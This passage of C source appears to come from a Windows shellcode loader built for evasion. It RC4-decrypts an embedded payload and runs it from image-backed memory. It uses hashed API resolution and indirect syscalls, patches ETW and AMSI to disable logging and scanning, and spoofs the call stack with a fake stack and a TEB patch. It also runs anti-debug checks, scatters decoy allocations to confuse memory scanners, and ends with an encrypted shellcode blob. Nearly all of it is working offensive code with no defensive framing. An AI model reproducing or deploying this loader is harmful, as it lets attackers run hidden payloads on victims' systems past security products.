    static const ULONG protos[4] = { PAGE_READWRITE, PAGE_READWRITE, PAGE_READWRITE, PAGE_EXECUTE_READ };
    static const ULONG types[4]  = { MEM_COMMIT | MEM_RESERVE, MEM_COMMIT | MEM_RESERVE,
                                     MEM_COMMIT | MEM_PRIVATE, MEM_COMMIT | MEM_RESERVE };

    for (i = 0; i < DECOY_COUNT; i++) {
        usize size = realSize + 0x100 + (usize)RngRange(0x6000);
        ptr  alloc = 0;
        ULONG type = types[RngRange(4)];
        decoys[i].base = 0;
        decoys[i].size = 0;
        decoys[i].protect = protos[RngRange(4)];
        decoys[i].used = 0;

        if (!NT_SUCCESS(NtAllocate(&alloc, &size, PAGE_READWRITE, type))) continue;

        /* structured content: a copy of the payload blob, padded with a
         * repeating table so the buffer does not look like noise */
        if (blob && blobLen) {
            usize off = 0;
            while (off + blobLen <= size) {
                CopyBuf((u8*)alloc + off, blob, blobLen);
                off += blobLen;
            }
            if (off < size) {
                usize rest = size - off;
                usize k = 0;
                while (k < rest) {
                    u64 v = 0x0011223344556677ull;
                    CopyBuf((u8*)alloc + off + k, (const u8*)&v, (rest - k) > 8 ? 8 : (rest - k));
                    k += 8;
                }
            }
        } else {
            RngFill((u8*)alloc, size);
        }

        decoys[i].base = alloc;
        decoys[i].size = size;
        decoys[i].used = 1;
        if ((i & 1) == 0) DelayMs(1 + RngRange(2));
    }
}

static void FreeDecoys(DECOY* decoys) {
    int i;
    for (i = 0; i < DECOY_COUNT; i++) {
        int idx = (int)RngRange(DECOY_COUNT);
        if (decoys[idx].used) {
            ZeroBuf((volatile u8*)decoys[idx].base, decoys[idx].size);
            NtFree(decoys[idx].base);
            decoys[idx].used = 0;
            decoys[idx].base = 0;
        }
    }
    for (i = 0; i < DECOY_COUNT; i++) {
        if (decoys[i].used) {
            ZeroBuf((volatile u8*)decoys[i].base, decoys[i].size);
            NtFree(decoys[i].base);
            decoys[i].used = 0;
        }
    }
}

/* ================================================================== */
/* 16. The payload area - image backed, never a private allocation      */
/* ================================================================== */

/*
 * The decrypted payload is staged inside our own image (.bss), so the
 * memory it runs from is backed by the image rather than by a private
 * allocation.  A kernel or hypervisor scanner looking for private
 * executable memory finds nothing.
 *
 * The area is page aligned and a multiple of the page size, so flipping it
 * to executable does not affect any other variable.
 */
static u8 g_PayloadArea[PAYLOAD_AREA_SIZE] __attribute__((aligned(0x1000)));

/* ================================================================== */
/* 17. Payload handling                                                 */
/* ================================================================== */

/* --- BEGIN PORTABLE CORE C --- */
static int DecryptPayload(const u8* blobIn, usize blobLen, u8* out, usize outCap, usize* outLen) {
    RC4_CTX ctx;
    u8 mainKey[KEY_LENGTH] = MAIN_KEY;
    usize off = 0;
    int insns = 0;

    *outLen = 0;
    if (!blobLen || !out || outCap < blobLen) return 0;
    CopyBuf(out, blobIn, blobLen);
    RC4_Init(&ctx, mainKey, KEY_LENGTH);
    RC4_Crypt(&ctx, out, (DWORD)blobLen);
    ZeroBuf((volatile u8*)&ctx, sizeof(ctx));
    ZeroBuf((volatile u8*)mainKey, KEY_LENGTH);

    /* the plaintext has to be a plausible instruction sequence */
    while (off < blobLen && insns < PAYLOAD_MIN_INSNS) {
        int len = DecodeInsnLen(out + off, blobLen - off);
        if (len <= 0) break;
        off += (usize)len;
        insns++;
    }
    if (insns < PAYLOAD_MIN_INSNS) { ZeroBuf((volatile u8*)out, blobLen); return 0; }

    *outLen = blobLen;
    return 1;
}

/* --- END PORTABLE CORE C --- */

/* ================================================================== */
/* 18. Console handling and detachment                                 */
/* ================================================================== */

typedef struct {
    DWORD cb;
    ptr   lpReserved, lpDesktop, lpTitle;
    DWORD dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars;
    DWORD dwFillAttribute, dwFlags;
    WORD  wShowWindow, cbReserved2;
    ptr   lpReserved2, hStdInput, hStdOutput, hStdError;
} MY_STARTUPINFOW;

typedef struct {
    ptr   hProcess, hThread;
    DWORD dwProcessId, dwThreadId;
} MY_PROCESS_INFORMATION;

#define DETACHED_PROCESS_FLAG 0x00000008u
#define MAX_PATH_W            520

static void IgnoreCtrlC(void) {
    ptr fn = g_hKernel32 ? ResolveFunction(g_hKernel32, HashName(NAME_SETCC)) : 0;
    if (fn) {
        typedef BOOL (*fn_sccc)(ptr, DWORD);
        ((fn_sccc)fn)(0, 1);
    }
}

static int CommandLineHas(const char* flag) {
    ptr fn = g_hKernel32 ? ResolveFunction(g_hKernel32, HashName(NAME_GETCMDLINE)) : 0;
    const u16* w;
    usize flen = LocalLen(flag);
    if (!fn) return 0;
    {
        typedef const u16* (*fn_gcl)(void);
        w = ((fn_gcl)fn)();
    }
    if (!w) return 0;
    for (; *w; w++) {
        usize k;
        for (k = 0; k < flen; k++) {
            u16 c = w[k];
            if (c > 0x7F) break;
            if ((char)((c >= 'A' && c <= 'Z') ? (c + 32) : c) != flag[k]) break;
        }
        if (k == flen) return 1;
    }
    return 0;
}

static int SpawnDetachedChild(void) {
    ptr fnCP, fnPath, fnClose;
    u16 path[MAX_PATH_W];
    u16 cmd[MAX_PATH_W + 64];
    DWORD n = 0, i;
    int ok;
    MY_STARTUPINFOW si;
    MY_PROCESS_INFORMATION pi;

    fnPath = g_hKernel32 ? ResolveFunction(g_hKernel32, HashName(NAME_GETMODPATH)) : 0;
    fnCP   = g_hKernel32 ? ResolveFunction(g_hKernel32, HashName(NAME_CREATEPROC)) : 0;
    if (!fnPath || !fnCP) return 0;

    ZeroBuf((volatile u8*)path, sizeof(path));
    ZeroBuf((volatile u8*)cmd, sizeof(cmd));
    {
        typedef DWORD (*fn_gmfn)(ptr, ptr, DWORD);
        ((fn_gmfn)fnPath)(0, path, MAX_PATH_W);
    }
    cmd[n++] = (u16)'"';
    for (i = 0; path[i] && n + 2 < MAX_PATH_W + 64; i++) cmd[n++] = path[i];
    cmd[n++] = (u16)'"';
    cmd[n++] = (u16)' ';
    cmd[n++] = (u16)'-'; cmd[n++] = (u16)'-';
    cmd[n++] = (u16)'p'; cmd[n++] = (u16)'a'; cmd[n++] = (u16)'y';
    cmd[n++] = (u16)'l'; cmd[n++] = (u16)'o'; cmd[n++] = (u16)'a';
    cmd[n++] = (u16)'d';
    cmd[n] = 0;

    ZeroBuf((volatile u8*)&si, sizeof(si));
    ZeroBuf((volatile u8*)&pi, sizeof(pi));
    si.cb = (DWORD)sizeof(si);
    {
        typedef BOOL (*fn_cp)(ptr, ptr, ptr, ptr, BOOL, DWORD, ptr, ptr, ptr, ptr);
        ok = ((fn_cp)fnCP)(0, cmd, 0, 0, MY_FALSE, DETACHED_PROCESS_FLAG, 0, 0, &si, &pi);
    }
    if (!ok) return 0;

    {
        ptr fnWait = ResolveFunction(g_hKernel32, HashName(NAME_WAITSINGLE));
        if (fnWait) {
            typedef DWORD (*fn_wfso)(ptr, DWORD);
            if (((fn_wfso)fnWait)(pi.hProcess, 500) != 0x00000102u) ok = 0;
        }
    }
    fnClose = ResolveFunction(g_hKernel32, HashName(NAME_CLOSEHANDLE));
    if (fnClose) {
        typedef BOOL (*fn_ch)(ptr);
        if (pi.hThread)  ((fn_ch)fnClose)(pi.hThread);
        if (pi.hProcess) ((fn_ch)fnClose)(pi.hProcess);
    }
    return ok;
}

/* ================================================================== */
/* 19. Execution                                                        */
/* ================================================================== */

static int InitSyscalls(void) {
    ptr a, b, c, d, e, f, h, i;

    g_hNtdll = GetModuleByHash(HashName(NAME_NTDLL));
    if (!g_hNtdll) return 0;
    g_hKernel32 = GetModuleByHash(HashName(NAME_KERNEL32));

    a = ResolveFunction(g_hNtdll, HashName(NAME_NT_ALLOC));
    b = ResolveFunction(g_hNtdll, HashName(NAME_NT_PROTECT));
    c = ResolveFunction(g_hNtdll, HashName(NAME_NT_FREE));
    d = ResolveFunction(g_hNtdll, HashName(NAME_NT_DELAY));
    e = ResolveFunction(g_hNtdll, HashName(NAME_NT_QPROC));
    f = ResolveFunction(g_hNtdll, HashName(NAME_NT_SETTHR));
    h = ResolveFunction(g_hNtdll, HashName(NAME_NT_GETCTX));
    i = ResolveFunction(g_hNtdll, HashName(NAME_NT_WRITEVM));
    if (!a || !b || !c || !d) return 0;

    if (!ResolveStubEx(a, &g_SsnAllocate, &g_GadgetAllocate)) return 0;
    if (!ResolveStubEx(b, &g_SsnProtect,  &g_GadgetProtect))  return 0;
    if (!ResolveStubEx(c, &g_SsnFree,      &g_GadgetFree))     return 0;
    if (!ResolveStubEx(d, &g_SsnDelay,     &g_GadgetDelay))    return 0;
    if (e) ResolveStubEx(e, &g_SsnQueryProcess, &g_GadgetQueryProcess);
    if (f) ResolveStubEx(f, &g_SsnSetThreadInfo, &g_GadgetSetThreadInfo);
    if (h) ResolveStubEx(h, &g_SsnGetContext, &g_GadgetGetContext);
    if (i) ResolveStubEx(i, &g_SsnWriteVm, &g_GadgetWriteVm);

    /* the gadget pool is built from the syscall stubs ntdll already has */
    g_PoolCount = CollectStubGadgets(g_hNtdll, g_Pool, GADGET_POOL);
    if (!g_PoolCount) {
        /* fall back to the resolved stubs */
        g_Pool[0] = g_GadgetAllocate; g_PoolCount = 1;
    }
    g_RetPoolCount = CollectRetGadgets(g_hNtdll, g_RetPool, RET_GADGETS, 1);
    if (!g_RetPoolCount)
        g_RetPoolCount = CollectRetGadgets(g_hNtdll, g_RetPool, RET_GADGETS, 0);
    if (!g_RetPoolCount) return 0;
    g_RetGadget = g_RetPool[0];

    TRACE("syscalls ready: %u ntdll gadgets, %u ret gadgets", g_PoolCount, g_RetPoolCount);
    return 1;
}

/* is a CET shadow stack in use on this machine? */
static int ShadowStackLikely(void) {
    ptr fn = g_hKernel32 ? ResolveFunction(g_hKernel32, HashName(NAME_MITPOLICY)) : 0;
    u64 policy[8];
    if (!fn) return 0;
    ZeroBuf((volatile u8*)policy, sizeof(policy));
    {
        /* GetProcessMitigationPolicy(ProcessMitigationPolicySystem = 1, ...) */
        typedef BOOL (*fn_gpmp)(DWORD, ptr, DWORD);
        if (!((fn_gpmp)fn)(1, policy, sizeof(policy))) return 0;
    }
    /* the second ULONG carries the CET shadow stack bits; the audit bits
     * mean the shadow stack is active or being watched */
    {
        ULONG bits = (ULONG)policy[1];
        if (bits & (1u << 3)) return 1;   /* AuditUserExeShadowStack */
        if (bits & (1u << 4)) return 1;   /* AuditUserShadowStack   */
    }
    return 0;
}

int ExecuteShellcode(u8* encShellcode, usize encLen) {
    DECOY decoys[DECOY_COUNT];
    FAKE_STACK fs;
    u8* payload = 0;
    usize payloadLen = 0;
    u64 savedBase = 0, savedLimit = 0;
    int result = 0;
    int tebPatched = 0;

    ZeroBuf((volatile u8*)decoys, sizeof(decoys));
    ZeroBuf((volatile u8*)&fs, sizeof(fs));

    TRACE("initialising");
    if (!InitSyscalls()) { TRACE("init failed"); return -1; }

    if (ShadowStackLikely()) {
        g_NoSpoof = 1;
        TRACE("a shadow stack seems to be in use, using the CET safe entry");
    }

    {
        u64 seed = GetTickCountQuad() ^ ReadTsc() ^ (u64)(usize)encShellcode;
        seed ^= seed >> 33;
        seed *= 0xFF51AFD7ED558CCDull;
        seed ^= seed >> 33;
        RngSeed(seed);
    }

        /*
     * ETW first: everything the loader does from here on is unrecorded.
     *
     * Patching amsi.dll and ntdll is the loudest thing this loader does,
     * and it is only worth it for a script based payload.  For a binary
     * payload `--no-patch` skips it entirely.
     */
    if (!g_NoPatch) {
#if ENABLE_ETW_PATCH
        PatchEtw();
#endif
#if ENABLE_AMSI_PATCH
        PatchAmsi();
#endif
    }

    if (!g_Quiet) {
        TRACE("anti-debug checks");
        if (!IsSafeToExecute()) { TRACE("not safe"); result = -2; goto cleanup; }
    }

    /* stage the payload inside our own image */
    if (!DecryptPayload(encShellcode, encLen, g_PayloadArea, sizeof(g_PayloadArea), &payloadLen)) {
        TRACE("decryption failed");
        result = -3;
        goto cleanup;
    }
    payload = g_PayloadArea;
    TRACE("payload staged (%llu bytes)", (unsigned long long)payloadLen);

#if ALLOW_DECOYS
    CreateDecoys(decoys, payloadLen, encShellcode, encLen);
    if (decoys[0].used && decoys[0].size >= payloadLen) {
        /* the payload lives in a decoy buffer as well, so the buffer that
         * runs looks like the others */
        CopyBuf((u8*)decoys[0].base, payload, payloadLen);
    }
#endif

    if (!BuildFakeStack(&fs)) { TRACE("fake stack failed"); result = -5; goto cleanup; }
    TRACE("fake stack at %p (%llu bytes)", fs.rsp, (unsigned long long)fs.size);

    /* make the staged payload executable - an image page, not a private one */
    {
        ptr  b = g_PayloadArea;
        usize s = sizeof(g_PayloadArea);
        ULONG old = 0;
        if (!NT_SUCCESS(NtProtect(&b, &s, PAGE_EXECUTE_READ, &old))) {
            TRACE("NtProtect on the payload failed");
            result = -6;
            goto cleanup;
        }
    }

    /* the TEB now describes the fabricated stack */
    ApplyTebStack(&fs, &savedBase, &savedLimit);
    tebPatched = 1;

    TRACE("running the payload");
    g_ScReturn = 0;
    CallShellcodeFakeStack(payload, fs.rsp);
    TRACE("payload returned");

cleanup:
    if (tebPatched) RestoreTebStack(savedBase, savedLimit);

    /* take the AMSI and ETW patches back out */
    RevertPatches();

    /* wipe the loader's own state: the real stack pointer and the ret
     * gadget must not survive in memory */
    g_RealRsp = 0;
    g_RetGadget = 0;

    if (fs.region) {
        /* the stack is inside the image: wipe it, but do not free it */
        ZeroBuf((volatile u8*)fs.region, fs.size);
        if (!fs.inImage) NtFree(fs.region);
    }
#if ALLOW_DECOYS
    FreeDecoys(decoys);
#else
    (void)decoys;
#endif
    if (payload) {
        /* the staging page is executable now, so it has to be made writable
         * again before it can be wiped */
        ptr  b = g_PayloadArea;
        usize sz = sizeof(g_PayloadArea);
        ULONG old = 0;
        NtProtect(&b, &sz, PAGE_READWRITE, &old);
        ZeroBuf((volatile u8*)payload, payloadLen);
    }
    return result;
}

/* ================================================================== */
/* 20. Entry point                                                      */
/* ================================================================== */

/*
 * The entry point.
 *
 * By default the payload runs in *this* process.  A child process is the
 * loudest thing a loader can do - process creation is reported to the
 * kernel by PsSetCreateProcessNotifyRoutine, to kernel ETW and to every
 * endpoint product's telemetry, so a self spawned child is visible no
 * matter what the userland does.  Running in process keeps the process
 * tree clean; Ctrl+C is neutralised by ignoring it outright.
 *
 * `--detach` spawns a detached child instead, which is only worth it when
 * the shell prompt has to come back immediately.
 */
void LoaderMain(void) {
    g_hKernel32 = GetModuleByHash(HashName(NAME_KERNEL32));

    /* the payload must survive the operator hitting Ctrl+C */
    IgnoreCtrlC();

    if (CommandLineHas("--no-spoof")) g_NoSpoof = 1;
    if (CommandLineHas("--no-patch")) g_NoPatch = 1;
    if (CommandLineHas("--quiet")) { g_NoPatch = 1; g_Quiet = 1; }

    if (CommandLineHas("--detach") && !CommandLineHas("--payload")) {
        if (SpawnDetachedChild()) {
            TRACE("detached child spawned");
            return;                 /* the thread ends, the process exits */
        }
        TRACE("spawn failed, running here");
    }

    ExecuteShellcode(encrypted_shellcode, encrypted_shellcode_len);
}

#ifdef LOADER_NO_CRT
__asm__(
    ".text\n"
    ".globl mainCRTStartup\n"
    ".intel_syntax noprefix\n"
    "mainCRTStartup:\n"
    "    and  rsp, -16\n"
    "    call LoaderMain\n"
    "    ret\n"          /* the thread ends normally, like any program */
    ".att_syntax\n"
);
#else
int main(void) {
    LoaderMain();
    return 0;
}
#endif

/* ================================================================== */
/* 21. The payload                                                      */
/* ================================================================== */

unsigned char encrypted_shellcode[] = "\xb0\x9e\x1c\x1f\x99\x2c\xdc\x5e\xe5\x2a\x9b\x02\xe9\x1e\x76\x0b\x17\xaf\xb0\x4e\x04\xec\x9b\x3b\xe0\x2b\xd5\xfb\xa6\xd5\xaa\x0b\xbb\xf5\xf9\x57\x9b\x78\xff\xeb\xe2\x61\xcb\x80\xc6\x14\xac\x8d\x78\x46\xba\x9a\xac\xc5\xc0\xb5\x09\xb5\x1f\x54\x5d\x3a\xa1\x3f\xa4\xa7\xb5\x67\xe3\x37\x4b\x03\xfa\x29\x9f\xd4\x8e\x4b\x73\x3a\x5a\x5e\x26\x7d\x7f\xd9\x76\xaa\x83\x24\xac\x8f\xdd\x84\x9b\xfe\x73\x49\xb0\x3d\x7a\xc4\xb1\x73\x7a\x1f\x06\xfb\x38\xa9\xd3\x9c\x04\xcf\xcf\x71\x88\xe5\x71\x66\xc8\xc1\x33\xb3\x1f\xf6\x8d\xa2\x0c\x08\x6b\x46\xca\xd4\x8b\x4b\x44\xdc\x9c\xf2\x03\x67\x03\xe6\xd4\xb8\xf4\x1f\xef\x8b\xbd\x5b\xf3\xed\xb7\x84\xe3\x39\xd6\x6d\x12\xd3\x98\x1f\xbf\xe7\x29\xa1\x7a\x8a\xbf\x3f\xf5\xb1\xde\xea\x70\xc2\x7f\x51\x37\x4a\x2e\x5b\x05\xc6\xfd\x26\x03\x5a\x85\xe7\x6e\x99\x7f\x5d\xb7\x55\x23\x86\xf5\x21\x09\x3f\xb4\x2f\x44\x3c\x8d\xb7\xb7\x48\x57\x8f\x12\x38\x62\x6e\x03\x1f\xc3\x31\xb5\x22\xdb\x5e\xc0\x38\x0f\x98\x72\x51\x7d\x3a\x7f\x8a\x21\x31\x41\x89\x61\x6a\x11\xe1\x5f\x56\x8b\x60\x42\xca\xb9\xc1\x85\x54\x7f\x02\x09\x24\xea\x9f\x48\xec\x64\xdf\x6a\x1d\x75\x42\x13\xcc\x32\x2f\x6a\x9f\x9f\x8a\x6b\x98\xc3\xc0\x95\x74\x1b\xb9\x7a\x52\xa9\xbc\xfc\x79\xe7\xf6\x93\xf2\x60\x26\x8a\x55\x72\x65\x3b\x33\x39\x51\x70\xbc\x3c\xf5\xd1\xab\x55\xf1\xf1\x26\x88\xe3\xc5\x85\xc9\xe1\xe5\x4f\xe8\x92\x64\xb0\x97\x0e\x3b\x36\x11\x35\x60\x90\x5d\x21\xad\xc3\xaf\x0f\x75\x94\x06\x0d\xaf\x62\xac\xa4\x82\x5d\xa8\x0e\x13\x34\x80\x49\x49\x98\xb2\xe1\xdd\x82\xe2\xa8\x7a\x25\xbe\xe9\x35\xef\x50\x0a\x0b\xaf\x1d\x61\x65\xb3\x9b\xeb\x37\xb5\x3e\xcc\x6a\x5b\xc4\x3d\x84\xb9\x21\x3a\xce\x40\x41\xfc\xd7\x63\x97\x82\xce\xfc\xcb\x63\xb3\x82\xb7\x73\x6e\x57\x1c\x3d\x17\x1b\x13\x56\xb0\xe5\x5e\x2c\x9f\x78\x02\x70\xbd\x71\x1b\x33\x66\x5f\xed\xbf\x94\x75\x37\x37\x4f\x66\x24\x60\x33\xb9\xda\x20\xdc\x0d\x37\x3d\x20\xbb\xe2\x04\x1a\xb4\xe8\xea\x4f\x8d\x81\xd5\x72\x94\xa8\xf2\x19\xcb\xbc\xef\x2c\xed\xad\xe3\x1c\xb8\xfd\x16\xbb\xed\xfb\x16\x36\x6f\xb2\x00\x4a\x09\x5a\xb4\xdd\x51\xf3\x3c\x03\xb3\xab\x06\x9a\x38\x95\x10\xff\xea\xf0\x49\xc4\xda\x23\x71\xe3";

unsigned long encrypted_shellcode_len = sizeof(encrypted_shellcode) - 1;
